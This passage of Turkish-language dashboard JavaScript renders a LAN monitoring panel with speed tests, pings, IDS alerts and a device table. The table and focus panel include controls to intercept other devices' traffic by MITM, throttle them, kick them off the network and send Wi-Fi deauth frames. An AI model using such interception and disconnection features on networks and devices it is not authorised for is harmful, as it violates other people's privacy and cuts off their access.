          return `<div class="bar-row">
            <div class="bar-top">
              <span><b>${escHtml(h.hour)}</b> <span style="color:var(--muted)">(${h.samples} ölçüm)</span></span>
              <span class="mono"><span class="c-green">↓${h.avg_down_mbps} Mbps</span> · Ping: ${h.avg_ping_ms != null ? h.avg_ping_ms + " ms" : "-"} · Kayıp: <b class="${h.loss_pct > 0 ? 'c-red' : 'c-green'}">%${h.loss_pct}</b></span>
            </div>
            <div class="bar-track"><div class="bar-fill" style="width:${okPct}%;background:${h.loss_pct > 5 ? 'var(--amber)' : 'linear-gradient(90deg,var(--green),var(--cyan))'}"></div></div>
          </div>`;
        }).join("")
      : '<div style="color:var(--dim);font-size:12px">Saatlik hız ve kesinti özeti için veri biriktiriliyor...</div>';
  }

  const rList = $("autoRulesList");
  if (rList) {
    const rules = appData.automation_rules || [];
    const trigMap = {join: "Ağa Bağlandı", leave: "Ağdan Ayrıldı", site: "Site Ziyareti"};
    rList.innerHTML = rules.length
      ? rules.map(r => `<div class="site-card">
          <div class="site-left">
            <span class="tag ${r.enabled ? 'tag-on' : 'tag-off'}">${escHtml(trigMap[r.trigger] || r.trigger)}</span>
            <span class="mono c-cyan">${escHtml(r.target || "*")}</span>
            ${r.action_target ? `<span class="site-raw">${escHtml(r.action_target)}</span>` : ""}
            <span class="feed-time">Tetik: ${r.hit_count || 0} (${escHtml(r.last_triggered || "-")})</span>
          </div>
          <div class="btn-group">
            <button class="btn btn-ghost" style="padding:4px 8px;font-size:11px" onclick="toggleAutoRule('${r.id}')">${r.enabled ? "Duraklat" : "Aç"}</button>
            <button class="btn btn-block" style="padding:4px 8px;font-size:11px" onclick="deleteAutoRule('${r.id}')">Sil</button>
          </div>
        </div>`).join("")
      : '<div style="color:var(--dim);font-size:12px;padding:10px">Henüz otomasyon kuralı yok. Yukarıdan hedef IP/MAC seçip kural ekleyebilirsiniz.</div>';
  }
}



async function triggerSpeedtest() {
  const btn = $("btnRunSpeedtest");
  if (btn) btn.disabled = true;
  try {
    const r = await fetch("/api/speedtest", {method: "POST"});
    const res = await r.json();
    showToast(res.msg || "Hız testi başlatıldı", res.ok ? "info" : "err");
    update();
  } catch (e) {
    showToast("Hız testi başlatılamadı: " + e.message, "err");
  } finally {
    if (btn && !(appData && appData.speedtest && appData.speedtest.running)) btn.disabled = false;
  }
}


async function runSafeBrowse() {
  const inp = $("safeBrowseUrlInput");
  const box = $("safeBrowseResult");
  if (!inp || !box) return;
  const url = inp.value.trim();
  const via_tor = Boolean($("safeBrowseTorCheck") && $("safeBrowseTorCheck").checked);
  if (!url) {
    showToast("Lütfen bir URL girin", "err");
    return;
  }
  box.textContent = "⏳ Güvenli başlık ve TLS/içerik analizi yapılıyor...";
  try {
    const r = await fetch("/api/safe_browse", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({url, via_tor})
    });
    const res = await r.json();
    if (!res.ok) {
      box.innerHTML = `<span class="c-red">⚠ ${escHtml(res.msg || "İstek başarısız")}</span>`;
      return;
    }
    const info = res.info || {};
    const sh = (info.security_headers || []).length ? info.security_headers.join(", ") : "Tespit edilmedi";
    box.innerHTML = `
      <div class="site-card" style="flex-direction:column;align-items:flex-start;gap:8px">
        <div class="site-left">
          <span class="tag ${info.https ? 'tag-on' : 'tag-rogue'}">${info.https ? 'HTTPS' : 'HTTP'} · ${escHtml(info.status_code || '')}</span>
          <b style="color:var(--text)">${escHtml(info.title || '')}</b>
          <span class="mono c-cyan">${escHtml(info.final_url || info.requested_url || '')}</span>
        </div>
        <div style="font-size:11.5px;color:var(--muted)"><b>Sunucu:</b> <span class="mono">${escHtml(info.server || '-')}</span> · <b>Güvenlik Başlıkları:</b> ${escHtml(sh)}</div>
        <div style="font-size:12px;color:var(--text);line-height:1.45">${escHtml(info.text_excerpt || '')}</div>
      </div>`;
  } catch (e) {
    box.innerHTML = `<span class="c-red">Hata: ${escHtml(e.message)}</span>`;
  }
}


let _seenPingCounts = {};


function syncTargetPingDevices() {
  const sel = $("targetPingSelect");
  if (!sel || !appData) return;
  const prev = sel.value;
  const opts = ['<option value="">Cihaz Seç veya IP Yaz...</option>'];
  if (appData.gateway) {
    opts.push(`<option value="${escHtml(appData.gateway)}" ${prev === appData.gateway ? "selected" : ""}>Modem (${escHtml(appData.gateway)})</option>`);
  }
  (appData.devices || []).forEach(d => {
    if (d.ip && d.ip !== appData.own_ip && d.ip !== appData.gateway) {
      opts.push(`<option value="${escHtml(d.ip)}" ${prev === d.ip ? "selected" : ""}>${escHtml(d.ip)} · ${escHtml(d.display_name)}</option>`);
    }
  });
  sel.innerHTML = opts.join("");
}

function onTargetPingSelectChange() {
  const sel = $("targetPingSelect");
  const inp = $("targetPingIpInput");
  if (sel && inp && sel.value) inp.value = sel.value;
}

async function runTargetPing() {
  const inp = $("targetPingIpInput");
  const cntSel = $("targetPingCountSelect");
  const portInp = $("targetPingPortInput");
  const box = $("targetPingResult");
  const badge = $("targetPingBadge");
  const btn = $("btnRunTargetPing");
  const target = ((inp && inp.value) || (focusIp || "") || "").trim();
  if (!target) {
    showToast("Lütfen bir hedef IP veya adres girin", "err");
    return;
  }
  const count = cntSel ? Number(cntSel.value || 4) : 4;
  const tcp_port = portInp ? Number((portInp.value || "").trim() || 0) : 0;

  if (btn) btn.disabled = true;
  if (badge) { badge.textContent = "Ölçülüyor..."; badge.className = "tag tag-watch"; }
  if (box) box.textContent = `⏳ ${target} hedefine ${count} paketlik ping gönderiliyor...`;

  try {
    const r = await fetch("/api/target_ping", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({target, count, timeout_ms: 900, tcp_port})
    });
    const res = await r.json();
    if (!res.ok || !res.result) {
      if (badge) { badge.textContent = "Hata"; badge.className = "tag tag-blk"; }
      if (box) box.innerHTML = `<span class="c-red">⚠ ${escHtml(res.msg || "Ping ölçümü başarısız")}</span>`;
      return;
    }
    const info = res.result;
    const isReachable = Number(info.received || 0) > 0;
    if (badge) {
      badge.textContent = isReachable ? `Yanıt Var (%${100 - Number(info.loss_pct || 0)} Başarı)` : "Yanıt Yok";
      badge.className = "tag " + (isReachable ? "tag-on" : "tag-blk");
    }
    const tcpHtml = info.tcp
      ? ` · <b>TCP:${escHtml(info.tcp.port)}:</b> ${info.tcp.open ? `<span class="c-green">Açık (${escHtml(info.tcp.ms)} ms)</span>` : `<span class="c-red">Kapalı</span>`}`
      : "";
    if (box) {
      box.innerHTML = `<div class="site-card" style="flex-wrap:wrap">
        <div class="site-left">
          <span class="feed-time">${escHtml(info.checked_at || "")}</span>
          <span class="feed-ip">${escHtml(info.target || "")}</span>
          <span class="mono"><b>${escHtml(info.received)}/${escHtml(info.sent)}</b> paket · Kayıp: <b class="${Number(info.loss_pct) > 0 ? 'c-red' : 'c-green'}">%${escHtml(info.loss_pct)}</b></span>
          <span class="mono c-cyan">Min/Ort/Max: ${info.min_ms ?? "-"} / ${info.avg_ms ?? "-"} / ${info.max_ms ?? "-"} ms</span>
          <span class="mono">Jitter: ${info.jitter_ms ?? "-"} ms</span>
          <span class="mono">TTL: ${info.ttl ?? "-"}</span>
          ${tcpHtml}
        </div>
      </div>`;
    }
  } catch (e) {
    if (badge) { badge.textContent = "Hata"; badge.className = "tag tag-blk"; }
    if (box) box.innerHTML = `<span class="c-red">Hata: ${escHtml(e.message)}</span>`;
  } finally {
    if (btn) btn.disabled = false;
  }
}


async function runEmergencyRestore() {
  if (!confirm("Tüm aktif müdahaleleri (İzle/Yavaşlat/Engelle) kaldırıp gizlilik/IP rotasyon ayarlarını güvenli varsayılana döndürmek istiyor musunuz?")) {
    return;
  }
  try {
    const r = await fetch("/api/emergency_restore", {method: "POST"});
    const res = await r.json();
    showToast(res.msg || "Güvenli sıfırlama tamamlandı", res.ok ? "ok" : "err");
    await update();
  } catch (e) {
    showToast("Sıfırlama hatası: " + e.message, "err");
  }
}

function renderSecurityAndPrivilege() {
  if (!appData) return;
  const priv = appData.privilege || {};
  const badge = $("privStatusBadge");
  const hint = $("privStatusHint");
  const box = $("securityAuditFeed");

  if (badge) {
    badge.textContent = priv.mode_label || "Standart";
    badge.className = "tag " + (priv.elevated ? "tag-on" : "tag-rogue");
  }
  if (hint) {
    hint.textContent = `Çalışma Yetkisi: ${priv.mode_label || "-"} · Scapy/Npcap: ${priv.scapy_ready ? "Hazır" : "Pasif"} · Yetkili işlemler ve sıfırlama kayıtları aşağıda tutulur.`;
  }
  if (box) {
    const logs = appData.security_audit || [];
    box.innerHTML = logs.length
      ? logs.map(l => {
          const isBad = l.status === "RED" || l.status === "HATA";
          return `<div class="site-card">
            <div class="site-left">
              <span class="feed-time">${escHtml(l.time || "-")}</span>
              <span class="tag ${isBad ? 'tag-blk' : 'tag-on'}">${escHtml(l.status || "OK")}</span>
              <span class="port-badge">${escHtml(l.action || "-")}</span>
              <span class="mono c-cyan">${escHtml(l.target || "-")}</span>
              <span style="color:var(--muted)">${escHtml(l.detail || "")}</span>
            </div>
          </div>`;
        }).join("")
      : '<div style="color:var(--dim);font-size:12px;padding:10px">Henüz güvenlik denetim kaydı oluşmadı.</div>';
  }
}

function renderIncomingPings() {
  if (!appData) return;
  syncTargetPingDevices();
  const list = appData.incoming_pings || [];
  const badge = $("incomingPingBadge");
  const hint = $("incomingPingSummary");
  const box = $("incomingPingFeed");

  const totalPings = list.reduce((acc, item) => acc + Number(item.count || 0), 0);
  if (badge) {
    badge.textContent = list.length ? `${list.length} Kaynak · ${totalPings} Ping` : "0 Kaynak";
    badge.className = "tag " + (list.length ? "tag-blk" : "tag-off");
  }
  if (hint) {
    hint.textContent = list.length
      ? `IP adresinize (${appData.own_ip}) ping atan ${list.length} cihaz tespit edildi ve takip ediliyor.`
      : `Kendi IP adresinize (${appData.own_ip}) henüz dışarıdan ping gelmedi.`;
  }

  list.forEach(item => {
    const prevCnt = _seenPingCounts[item.ip] || 0;
    const curCnt = Number(item.count || 0);
    if (curCnt > prevCnt && prevCnt > 0) {
      showToast(`Ping uyarısı: ${item.ip} (${item.device_name || "Cihaz"}) IP'nize ping gönderdi (#${curCnt})`, "err");
    } else if (curCnt > 0 && prevCnt === 0) {
      showToast(`Yeni ping kaynağı: ${item.ip} (${item.device_name || "Cihaz"}) IP'nize ping atıyor!`, "err");
    }
    _seenPingCounts[item.ip] = curCnt;
  });

  if (box) {
    box.innerHTML = list.length
      ? list.map(item => `
          <div class="site-card">
            <div class="site-left">
              <span class="feed-time">${escHtml(item.last_seen || "-")}</span>
              <span class="feed-ip">${escHtml(item.ip)}</span>
              <span class="site-dev">${escHtml(item.device_name || item.ip)}</span>
              <span class="site-raw">${escHtml(item.mac && item.mac !== "-" ? item.mac : "")}</span>
              <span class="tag tag-blk">${escHtml(item.count || 1)} Ping</span>
            </div>
            <div class="btn-group">
              <button class="btn btn-watch" style="padding:4px 8px;font-size:11px" onclick="openDeviceFocus('${escHtml(item.ip)}','${escHtml(item.mac || "")}',true)">Takip / Odak</button>
              <button class="btn btn-block" style="padding:4px 8px;font-size:11px" onclick="setDeviceMode('${escHtml(item.ip)}','${escHtml(item.mac || "")}','block')">Ağdan At</button>
            </div>
          </div>`).join("")
      : '<div style="color:var(--dim);font-size:12px;padding:10px">IP adresinize ping gönderen cihaz algılandığında burada listelenir ve takip edilir.</div>';
  }
}


function renderIdsAlerts() {
  if (!appData) return;
  const active = Boolean(appData.ids_active);
  const gw = appData.ids_gateway || {};
  const alerts = appData.ids_alerts || [];
  const badge = $("idsStatusBadge");
  const hint = $("idsStatusSummary");
  const box = $("idsAlertsFeed");

  if (badge) {
    badge.textContent = active ? (alerts.length ? `AKTİF · ${alerts.length} Alarm` : "IDS AKTİF") : "IDS PASİF";
    badge.className = "tag " + (!active ? "tag-off" : alerts.length ? "tag-blk" : "tag-on");
  }
  if (hint) {
    hint.textContent = active
      ? `Sabitlenen Gateway: ${gw.ip || "-"} (${gw.mac || "MAC bekleniyor"}) · Evil Twin, ARP Spoof, Rogue DHCP ve DNS yönlendirme izleniyor`
      : "NetGuardIDS pasif (netguard_ids.py veya Scapy/Npcap kontrol edin)";
  }
  if (box) {
    box.innerHTML = alerts.length
      ? alerts.map(a => {
          const sev = (a.severity || "HIGH").toUpperCase();
          const cls = sev === "CRITICAL" ? "tag-blk" : sev === "HIGH" ? "tag-rogue" : "tag-watch";
          return `<div class="site-card">
            <div class="site-left">
              <span class="feed-time">${escHtml(a.timestamp || "-")}</span>
              <span class="tag ${cls}">${escHtml(sev)}</span>
              <span class="port-badge">${escHtml(a.type || "IDS")}</span>
              <span>${escHtml(a.message || "")}</span>
            </div>
          </div>`;
        }).join("")
      : '<div style="color:var(--dim);font-size:12px;padding:12px">Henüz IDS güvenlik alarmı tetiklenmedi. Ağ temiz görünüyor.</div>';
  }

  const navB = $("navPingIdsBadge");
  if (navB) {
    const pingCnt = (appData.incoming_pings || []).length;
    const totalCnt = pingCnt + alerts.length;
    navB.textContent = totalCnt;
    navB.className = "nav-badge" + (totalCnt > 0 ? " live" : "");
  }
  renderSecurityAndPrivilege();
}


function renderTorBadge() {
  if (!appData) return;
  const tor = appData.tor || {};
  const b = $("torProxyBadge");
  if (b) {
    b.textContent = tor.available ? `✓ ${tor.label || "Tor Aktif"}` : "Tor Kapalı";
    b.className = "tag " + (tor.available ? "tag-on" : "tag-off");
  }
}


function renderSpeedtestBadge() {
  if (!appData) return;
  const st = appData.speedtest || {};
  const btn = $("btnRunSpeedtest");
  const badge = $("speedtestResultBadge");
  const line = $("speedtestSummaryLine");
  if (btn) {
    btn.disabled = Boolean(st.running);
    btn.innerHTML = st.running
      ? `⏳ Ölçülüyor...`
      : `${UI_ICONS.zap} Hız Testi Başlat`;
  }
  if (badge) {
    if (st.running) {
      badge.textContent = "Hat Testi: Ölçülüyor...";
    } else if (st.download_mbps != null || st.upload_mbps != null) {
      badge.textContent = `↓ ${st.download_mbps ?? "-"} Mbps · ↑ ${st.upload_mbps ?? "-"} Mbps (${st.ping_ms ?? "-"} ms)`;
    } else if (st.error) {
      badge.textContent = "Hat Testi: Hata";
    } else {
      badge.textContent = "Hat Testi: Henüz yapılmadı";
    }
  }
  if (line && st.last_run) {
    line.textContent = st.error
      ? `Son test (${st.last_run}) hatası: ${st.error}`
      : `Son hat testi (${st.last_run} · ${st.server}): ↓ ${st.download_mbps ?? "-"} Mbps / ↑ ${st.upload_mbps ?? "-"} Mbps · Ping: ${st.ping_ms ?? "-"} ms`;
  }
}


function renderNetworkDensity() {
  if (!appData) return;
  const tr = appData.traffic;
  const downMbps = (tr.down * 8 / 1000).toFixed(2);
  const upMbps = (tr.up * 8 / 1000).toFixed(2);
  const peakDownMbps = Math.max(tr.peak_down * 8 / 1000, 0.01);
  const peakUpMbps = Math.max(tr.peak_up * 8 / 1000, 0.01);
  const downPct = Math.min(100, Math.round((downMbps / peakDownMbps) * 100));
  const upPct = Math.min(100, Math.round((upMbps / peakUpMbps) * 100));

  $("densDownPct").textContent = downPct + "%";
  $("densDownBar").style.width = downPct + "%";
  $("densDownSub").textContent = `${downMbps} / ${peakDownMbps.toFixed(2)} Mbps (zirveye göre)`;

  $("densUpPct").textContent = upPct + "%";
  $("densUpBar").style.width = upPct + "%";
  $("densUpSub").textContent = `${upMbps} / ${peakUpMbps.toFixed(2)} Mbps (zirveye göre)`;

  const gw = appData.ping.gateway, net = appData.ping.internet;
  const totalSent = (gw.total_sent || 0) + (net.total_sent || 0);
  const totalOk = (gw.total_ok || 0) + (net.total_ok || 0);
  const successPct = totalSent ? Math.round((totalOk / totalSent) * 100) : 0;
  $("densPingCount").textContent = totalSent;
  $("densPingSub").textContent = `Modem + İnternet · başarı oranı %${successPct}`;

  $("densConnCount").textContent = tr.connections;
}


function classifyDeviceKind(d) {
  if (!d) return "other";
  const t = String(d.device_type || "").toLowerCase();
  const v = String(d.vendor || "").toLowerCase();
  const h = String(d.hostname || "").toLowerCase();
  const blob = `${t} ${v} ${h}`;
  const ports = d.ports || [];

  if (t.includes("modem") || t.includes("gateway") || t.includes("router") || t.includes("access point") || t.includes("ağ cihazı") || t.includes("ruijie") || /^rap\d/.test(h)) {
    return "network";
  }
  if (t.includes("kamera") || t.includes("yazıcı") || t.includes("chromecast") || t.includes("tv") || t.includes("konsol") || t.includes("iot") || ports.includes(554) || ports.includes(9100)) {
    return "iot";
  }
  if (t.includes("iphone") || t.includes("ipad") || t.includes("telefon") || t.includes("tablet") || t.includes("mobil") || /galaxy|redmi|poco|xiaomi|huawei|honor|oppo|vivo|oneplus|pixel/.test(blob)) {
    return "phone";
  }
  if (t.includes("macbook") || t.includes("mbp") || t.includes("mba") || t.includes("laptop") || t.includes("notebook") || /macbook|thinkpad|ideapad|probook|elitebook|pavilion|latitude|inspiron|darwin|macos|mac-os/.test(blob) || ports.includes(548)) {
    return "laptop";
  }
  if (t.includes("bilgisayar") || t.includes("pc") || /mac|imac|mac-mini|macmini|mac-studio|desktop-|win-|windows|intel|realtek|lenovo|dell|hp|asus|msi|acer/.test(blob) || ports.includes(445) || ports.includes(3389)) {
    return "desktop";
  }
  return "other";
}

function renderDeviceTypeSummary() {
  if (!appData) return;
  const box = $("devTypeSummaryBox");
  if (!box) return;

  const devs = appData.devices || [];
  const totalAll = devs.length;
  const activeAll = devs.filter(d => d.active).length;

  const buckets = {
    laptop:  { label: "Laptop / MacBook", active: 0, total: 0, cls: "c-cyan" },
    phone:   { label: "Telefon / Tablet", active: 0, total: 0, cls: "c-green" },
    desktop: { label: "Masaüstü / PC",    active: 0, total: 0, cls: "c-indigo" },
    network: { label: "Modem / Ağ / AP",  active: 0, total: 0, cls: "c-amber" },
    iot:     { label: "TV / Kamera / IoT",active: 0, total: 0, cls: "c-violet" },
    other:   { label: "Diğer / Bilinmiyor",active: 0, total: 0, cls: "c-dim" },
  };

  devs.forEach(d => {
    const k = classifyDeviceKind(d);
    const b = buckets[k] || buckets.other;
    b.total += 1;
    if (d.active) b.active += 1;
  });

  const parts = Object.values(buckets)
    .filter(b => b.total > 0)
    .map(b => `<span class="site-dev" style="background:#090e1a;border:1px solid var(--border)"><b class="${b.cls}">${b.active}</b>/${b.total} ${escHtml(b.label)}</span>`);

  box.innerHTML = `<span class="mono" style="color:var(--muted);margin-right:4px">Aktif/Kayıtlı: <b class="c-green">${activeAll}</b>/${totalAll}</span>` + (parts.join("") || '<span style="color:var(--dim)">Cihaz yok</span>');
}

function renderOverviewWidgets() {
  if (!appData) return;
  const sorted = [...appData.devices]
    .map(d => ({...d, tot: (d.rx_bytes || 0) + (d.tx_bytes || 0)}))
    .filter(d => d.tot > 0)
    .sort((a, b) => b.tot - a.tot)
    .slice(0, 5);

  const maxBytes = sorted.length ? sorted[0].tot : 1;
  $("topTalkersBox").innerHTML = sorted.length
    ? sorted.map(d => {
        const pct = Math.max(4, Math.round((d.tot / maxBytes) * 100));
        return `<div class="bar-row">
          <div class="bar-top">
            <span><b>${d.display_name}</b> <span style="color:var(--muted)">(${d.ip})</span></span>
            <span class="mono"><span class="c-green">↓${d.down_kbps} Kbps</span> · <b>${fmtB(d.tot)}</b></span>
          </div>
          <div class="bar-track"><div class="bar-fill" style="width:${pct}%"></div></div>
        </div>`;
      }).join("")
    : '<div style="color:var(--dim);font-size:12px">Henüz cihaz trafik verisi oluşmadı.</div>';

  const apps = appData.top_apps || [];
  const maxApp = apps.length ? apps[0].count : 1;
  $("topAppsBox").innerHTML = apps.length
    ? apps.slice(0, 5).map(a => {
        const pct = Math.max(6, Math.round((a.count / maxApp) * 100));
        return `<div class="bar-row">
          <div class="bar-top">
            <span style="font-weight:600">${a.app}</span>
            <span class="mono c-cyan">${a.count} ziyaret</span>
          </div>
          <div class="bar-track"><div class="bar-fill" style="width:${pct}%;background:linear-gradient(90deg,var(--green),var(--cyan))"></div></div>
        </div>`;
      }).join("")
    : '<div style="color:var(--dim);font-size:12px">Site ziyareti bekleniyor...</div>';
}

function renderDevices() {
  if (!appData) return;
  const q = $("devSearch").value.trim().toLowerCase();
  const rows = appData.devices.filter(d => {
    if (currentFilter === "active" && !d.active) return false;
    if (currentFilter === "passive" && d.active) return false;
    if (currentFilter === "controlled" && d.control_mode === "normal") return false;
    if (!q) return true;
    return [d.ip, d.mac, d.alias, d.vendor, d.device_type, d.hostname, d.current_app, (d.ports || []).join(" ")]
      .join(" ").toLowerCase().includes(q);
  });

  const rank = d => d.control_mode === "block" ? 0 : d.control_mode === "watch" ? 1
    : d.control_mode === "throttle" ? 2 : d.active ? 3 : 4;
  rows.sort((a, b) => rank(a) - rank(b) || Number(a.ip.split(".").pop()) - Number(b.ip.split(".").pop()));

  const hint = $("devCountHint");
  if (hint) hint.textContent = `${rows.length} / ${appData.devices.length} cihaz gösteriliyor`;

  const tb = $("devTableBody");
  tb.replaceChildren();
  if (!rows.length) {
    tb.innerHTML = '<tr><td colspan="9"><div class="empty-state"><div class="es-icon">🔎</div>Filtreye uyan cihaz bulunamadı</div></td></tr>';
    return;
  }

  rows.forEach(d => {
    const tr = document.createElement("tr");
    const ks = d.kick_status || {};
    if (d.control_mode === "block") tr.className = ks.verified ? "row-blocked" : "row-watch";
    else if (d.control_mode === "watch" || d.control_mode === "throttle") tr.className = "row-watch";

    tr.innerHTML = `
      <td class="mono"><b>${d.ip}</b>${d.is_rogue_client ? '<div><span class="tag tag-rogue" style="font-size:9.5px;padding:2px 6px">Sahte Wi-Fi</span></div>' : ''}${d.open_vuln_count > 0 ? `<div><span class="tag ${d.has_critical_vuln ? 'tag-blk' : 'tag-rogue'}" style="font-size:9.5px;padding:2px 6px;margin-top:3px">⚠ ${d.open_vuln_count} Açık CVE</span></div>` : ''}</td>
      <td>
        <div style="font-weight:600">${d.display_name} <span class="edit-icon" title="Cihaza özel isim ver" onclick="editDeviceAlias('${d.mac}','${(d.alias||'').replace(/'/g,'')}')">${UI_ICONS.edit}</span></div>
        <div style="font-size:11px;color:var(--muted)">${d.device_type}${d.type_is_custom ? ' <span class="tag-custom-type" title="Manuel belirlendi">(manuel)</span>' : ''} <span class="edit-icon" title="Cihaz türünü düzelt/belirle" onclick="editDeviceType('${d.mac}','${(d.device_type||'').replace(/'/g,'')}')">${UI_ICONS.tag}</span></div>
      </td>
      <td><div class="mono">${d.mac}</div><div style="font-size:11px;color:var(--cyan)">${d.vendor}</div></td>
      <td>
        <div style="font-size:11.5px;color:var(--green);margin-bottom:2px;font-weight:500">${d.current_app !== "-" ? d.current_app : ""}</div>
        ${(d.ports && d.ports.length) ? d.ports.slice(0, 4).map(p => `<span class="port-badge">${p}</span>`).join("") : '<span style="color:var(--dim)">-</span>'}
      </td>
      <td class="mono"><span class="c-green">↓${d.down_kbps}</span> / <span class="c-cyan">↑${d.up_kbps}</span> <span style="font-size:10px;color:var(--dim)">Kbps</span></td>
      <td class="mono">${fmtB((d.rx_bytes || 0) + (d.tx_bytes || 0))}</td>
      <td class="mono ${d.ping_ms != null ? msCls(d.ping_ms) : ""}">${d.ping_ms != null ? d.ping_ms + " ms" : "-"}</td>
      <td>
        ${d.control_mode === "block"
            ? (ks.verified
                ? `<span class="tag tag-blk" title="${escHtml(ks.reason || '')}">✓ Atıldı (Onaylı)</span>`
                : ks.status_label === "Atılıyor..."
                  ? `<span class="tag tag-rogue" title="${escHtml(ks.reason || '')}">⏳ Atılıyor...</span>`
                  : `<span class="tag tag-rogue" title="${escHtml(ks.reason || '')}">✕ Atılamadı · Trafik Var</span>`)
          : d.control_mode === "throttle" ? '<span class="tag tag-rogue">Hız Kısıtlı</span>'
          : d.control_mode === "watch" ? '<span class="tag tag-watch">İzlemede</span>'
          : d.ping_closed_active ? '<span class="tag tag-rogue" title="ICMP ping yanıtı yok ama son ağ/paket hareketi algılandı">Aktif (Ping Kapalı)</span>'
          : d.active ? '<span class="tag tag-on">Aktif</span>'
          : '<span class="tag tag-off">Pasif</span>'}${d.control_mode === "block" && !ks.verified ? `<div style="font-size:10px;color:var(--amber);margin-top:2px">${escHtml(ks.reason || "")}</div>` : ""}
      </td>
      <td class="act-cell"></td>
    `;

    const tdAct = tr.querySelector(".act-cell");
    const grp = document.createElement("div");
    grp.className = "btn-group";

    if (d.ip === appData.own_ip || d.ip === appData.gateway) {
      const bDet = document.createElement("button");
      bDet.className = "btn btn-watch";
      bDet.innerHTML = `${UI_ICONS.target} Paneli Aç`;
      bDet.onclick = () => openDeviceFocus(d.ip, d.mac, false);
      grp.appendChild(bDet);

      const bScan = document.createElement("button");
      bScan.className = "btn btn-ghost";
      bScan.innerHTML = `${UI_ICONS.search} Tara`;
      bScan.title = "Açık portları ve servisleri tara";
      bScan.onclick = () => scanDevicePorts(d.ip, d.mac);
      grp.appendChild(bScan);
    } else {
      const bWatch = document.createElement("button");
      bWatch.className = "btn btn-watch" + (d.control_mode === "watch" ? " active" : "");
      bWatch.innerHTML = d.control_mode === "watch" ? `${UI_ICONS.target} Odak` : `${UI_ICONS.eye} İzle`;
      bWatch.disabled = !appData.has_scapy;
      bWatch.onclick = () => openDeviceFocus(d.ip, d.mac, true);

      const bThr = document.createElement("button");
      bThr.className = "btn btn-amber" + (d.control_mode === "throttle" ? " active" : "");
      bThr.innerHTML = d.control_mode === "throttle" ? `${UI_ICONS.check} Normal` : `${UI_ICONS.gauge} Yavaşlat`;
      bThr.disabled = !appData.has_scapy;
      bThr.onclick = () => setDeviceMode(d.ip, d.mac, d.control_mode === "throttle" ? "normal" : "throttle");

      const bBlock = document.createElement("button");
      bBlock.className = "btn btn-block" + (d.control_mode === "block" ? " active" : "");
      bBlock.innerHTML = d.control_mode === "block" ? `${UI_ICONS.check} Geri Al` : `${UI_ICONS.ban} Ağdan At`;
      bBlock.disabled = !appData.has_scapy;
      bBlock.onclick = () => setDeviceMode(d.ip, d.mac, d.control_mode === "block" ? "normal" : "block");

      grp.append(bWatch, bThr, bBlock);

      const bScan = document.createElement("button");
      bScan.className = "btn btn-ghost";
      bScan.innerHTML = `${UI_ICONS.search} Tara`;
      bScan.title = "Açık portları ve servisleri tara";
      bScan.onclick = () => scanDevicePorts(d.ip, d.mac);
      grp.appendChild(bScan);

      if (!d.active) {
        const bWol = document.createElement("button");
        bWol.className = "btn btn-ghost";
        bWol.innerHTML = `${UI_ICONS.zap} Uyandır`;
        bWol.onclick = () => sendWol(d.mac);
        grp.appendChild(bWol);
      }
    }
    tdAct.appendChild(grp);
    tb.appendChild(tr);
  });
}

function renderFocusPanel() {
  if (!appData) return;
  const sel = $("focusSelect");
  const curVal = focusIp || "";
  sel.innerHTML = '<option value="">-- İzlenecek Cihazı Seçin --</option>' +
    appData.devices.map(d => `<option value="${d.ip}" ${d.ip === curVal ? "selected" : ""}>${d.ip} — ${d.display_name} (${d.vendor}) ${d.control_mode === "watch" ? "[CANLI İZLENİYOR]" : d.control_mode === "block" ? "[ATILDI]" : ""}</option>`).join("");

  const d = appData.devices.find(x => x.ip === focusIp);
  if (!d) {
    $("focusEmpty").style.display = "block";
    $("focusContent").style.display = "none";
    return;
  }

  $("focusEmpty").style.display = "none";
  $("focusContent").style.display = "block";

  const fks = d.kick_status || {};
  const modeDesc = d.control_mode === "watch"
    ? "GERÇEK TRAFİK KÖPRÜSÜ (MITM) AKTİF"
    : d.control_mode === "block"
      ? (fks.verified ? "AĞ BAĞLANTISI KESİLDİ (TRAFİK DURDU · ONAYLANDI)" : `${(fks.status_label || "ATILAMADI").toUpperCase()}: ${fks.reason || "Trafik devam ediyor"}`)
      : "STANDART GÖRÜNÜM";
  $("fcSub").textContent = `${d.device_type} · ${modeDesc}`;
  $("fcTitle").textContent = `${d.display_name} (${d.ip})`;
  $("fcMeta").textContent = `MAC: ${d.mac} · Üretici: ${d.vendor} · Açık Portlar: ${(d.ports && d.ports.length) ? d.ports.join(", ") : "Yok"}`;

  $("fcDown").textContent = d.down_kbps + " Kbps";
  $("fcDownPeak").textContent = "Zirve: " + d.peak_down_kbps + " Kbps";
  $("fcUp").textContent = d.up_kbps + " Kbps";
  $("fcUpPeak").textContent = "Zirve: " + d.peak_up_kbps + " Kbps";
  $("fcTot").textContent = fmtB((d.rx_bytes || 0) + (d.tx_bytes || 0));
  $("fcTotSub").textContent = `↓ ${fmtB(d.rx_bytes || 0)} · ↑ ${fmtB(d.tx_bytes || 0)}`;
  $("fcApp").textContent = d.current_app || "-";
  {
    const rttS = computeDevRttStats(d);
    const zLbl = getDevProximityZone(d);
    const pStr = rttS.last != null ? `${rttS.last} ms (Jitter: ${rttS.jitter ?? 0} ms)` : "Yanıt yok";
    $("fcPing").textContent = `Gecikme: ${pStr} · ${rttS.tier} · ${zLbl}`;
  }

  const actBox = $("fcActions");
  actBox.replaceChildren();
  const bScanNow = document.createElement("button");
  bScanNow.className = "btn btn-ghost";
  bScanNow.textContent = "🔍 Port & Sürüm Tara";
  bScanNow.onclick = () => runDeepScan();
  actBox.appendChild(bScanNow);
  if (d.ip !== appData.own_ip && d.ip !== appData.gateway) {
    const bW = document.createElement("button");
    bW.className = "btn btn-watch" + (d.control_mode === "watch" ? " active" : "");
    bW.textContent = d.control_mode === "watch" ? "⏹ İzlemeyi Durdur" : "👁️ Gerçek Trafiği İzle (MITM)";
    bW.disabled = !appData.has_scapy;
    bW.onclick = () => setDeviceMode(d.ip, d.mac, d.control_mode === "watch" ? "normal" : "watch");

    const bB = document.createElement("button");
    bB.className = "btn btn-block" + (d.control_mode === "block" ? " active" : "");
    bB.textContent = d.control_mode === "block" ? "✓ İnterneti Geri Ver" : "⛔ Cihazı Ağdan At";
    bB.disabled = !appData.has_scapy;
    bB.onclick = () => setDeviceMode(d.ip, d.mac, d.control_mode === "block" ? "normal" : "block");

    const bDeauth = document.createElement("button");
    bDeauth.className = "btn btn-amber";
    bDeauth.textContent = "📡 802.11 Deauth Gönder";
